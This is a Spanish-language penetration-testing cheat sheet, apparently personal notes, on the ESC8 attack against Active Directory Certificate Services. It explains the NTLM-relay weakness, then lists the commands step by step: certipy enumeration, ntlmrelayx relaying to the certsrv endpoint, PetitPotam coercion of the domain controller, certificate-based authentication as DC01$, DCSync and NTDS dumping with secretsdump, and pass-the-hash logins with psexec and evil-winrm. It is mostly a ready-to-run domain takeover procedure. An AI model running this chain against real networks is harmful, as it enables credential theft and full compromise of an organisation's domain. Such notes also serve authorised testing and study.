# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC8  

# ESC8 - NTLM Relay to AD CS HTTP Endpoints

## ¿Por qué funciona?

* **Web Enrollment** (`/certsrv`) acepta autenticación **NTLM** sobre HTTP → sin firma ni protección contra relay
* Forzamos a una máquina (ej. el DC) a autenticarse contra nosotros con **coerción** (PetitPotam, PrinterBug, DFSCoerce)
* Hacemos **relay** de esa autenticación al endpoint de la CA → la CA cree que es el DC quien pide el certificado
* Pedimos un certificado con el template `DomainController` → autenticamos como `DC$` con **PKINIT** → **DCSync**

! No se puede hacer relay a la **misma máquina** que se autentica → funciona mejor cuando la CA está en un servidor distinto al DC
! HTTPS **sin EPA** (Extended Protection for Authentication) también es vulnerable

---

La CA tiene habilitada la inscripción web por HTTP (o HTTPS sin EPA). Se puede hacer relay de una autenticación NTLM forzada hacia ese endpoint y obtener un certificado a nombre de la máquina coaccionada.

Requisitos (todos deben cumplirse):
* **Web Enrollment** → `HTTP Enabled: True`, o HTTPS sin EPA
* **NTLM** habilitado en el dominio
* **Coerción** posible contra la víctima (DC u otra máquina privilegiada)
* **Template** que la víctima pueda inscribir con EKU de autenticación → `DomainController` / `Machine`

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
```

## ESC 8: Forma 1

* [PetitPotam](https://github.com/topotam/PetitPotam)

```bash 
Paso 1:
❯ curl http://IP/certsrv/    # Saber si la máquina víctima tiene activado 'Microsoft Active Directory Certificate Services'

❯ certipy find -u user@domain -p password -dc-ip DC_IP
# Otra forma de hacerlo si ya se tienen credenciales de algun usuario de dominio para identificar la máquina que tiene el CA 
```

```bash 
Paso 2:
# Reenvía las credenciales 
❯ impacket-ntlmrelayx -t http://IP/certsrv/certfnsh.asp -smb2support --adcs --template domaincontroller

	# smb2support = Habilita soporte para SMB2
	# adcs = Activa el modo AD CS (Vamos a abusar de certificados)
	# template = Plantilla a utilizar 

# PLANTILLAS:
- DomainController
- KerberosAuthentication
- Machine 
```

```bash 
Paso 3:
❯ python3 PetitPotam.py IP_Kali IP_DC
# Si falla, es porque necesita autenticación 

# Ejecutar el ataque y el certificado se guarda en un archivo 'dc01.pfx'
❯ python3 PetitPotam.py -d domain.corp -u 'user' -p 'P@$$w0rd123!' IP_Kali IP_DC

	# IP_Kali = Dirección IP de la máquina atacante 
	# IP_DC   = Dirección IP del DC

# Utilizar esta manera si se tiene el HASH NT 
❯ python3 PetitPotam.py -d domain.corp -u 'user' -hashes 
':259745cb123a52aa2e693aaacca2db52' IP_Kali IP_DC

Nota:
	- Si el ataque fue exitoso, se obtendrá un certificado que se puede usar con Rubeus para solicitar un TGT.
```

```bash 
Paso 4:
# Obtener el TGT como DC01$ (Cuenta de máquina)
❯ certipy-ad auth -pfx dc01.pfx -username 'DC01$' -domain domain.corp -dc-ip IP_DC

	# pfx = Certificado a usar obtenido del comando anterior
	# username = DC01$ cuenta de máquina 

# Validar el hash NT
❯ nxc smb IP -u 'DC01$' -H 24e014f2ac9bbe2ec3be1571fe9de936
```

```bash 
Paso 5:
# Hacer DCSYNC
❯ impacket-secretsdump -hashes :24e014f2ac9bbe2ec3be1571fe9de936 domain.corp/'DC01$'@IP_DC 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 

Paso 6:
# Ingresar como la cuenta Administrator 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u 'Administrator' -H '4366ec0f86e29be2a4a5e87a1ba922ec'


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```


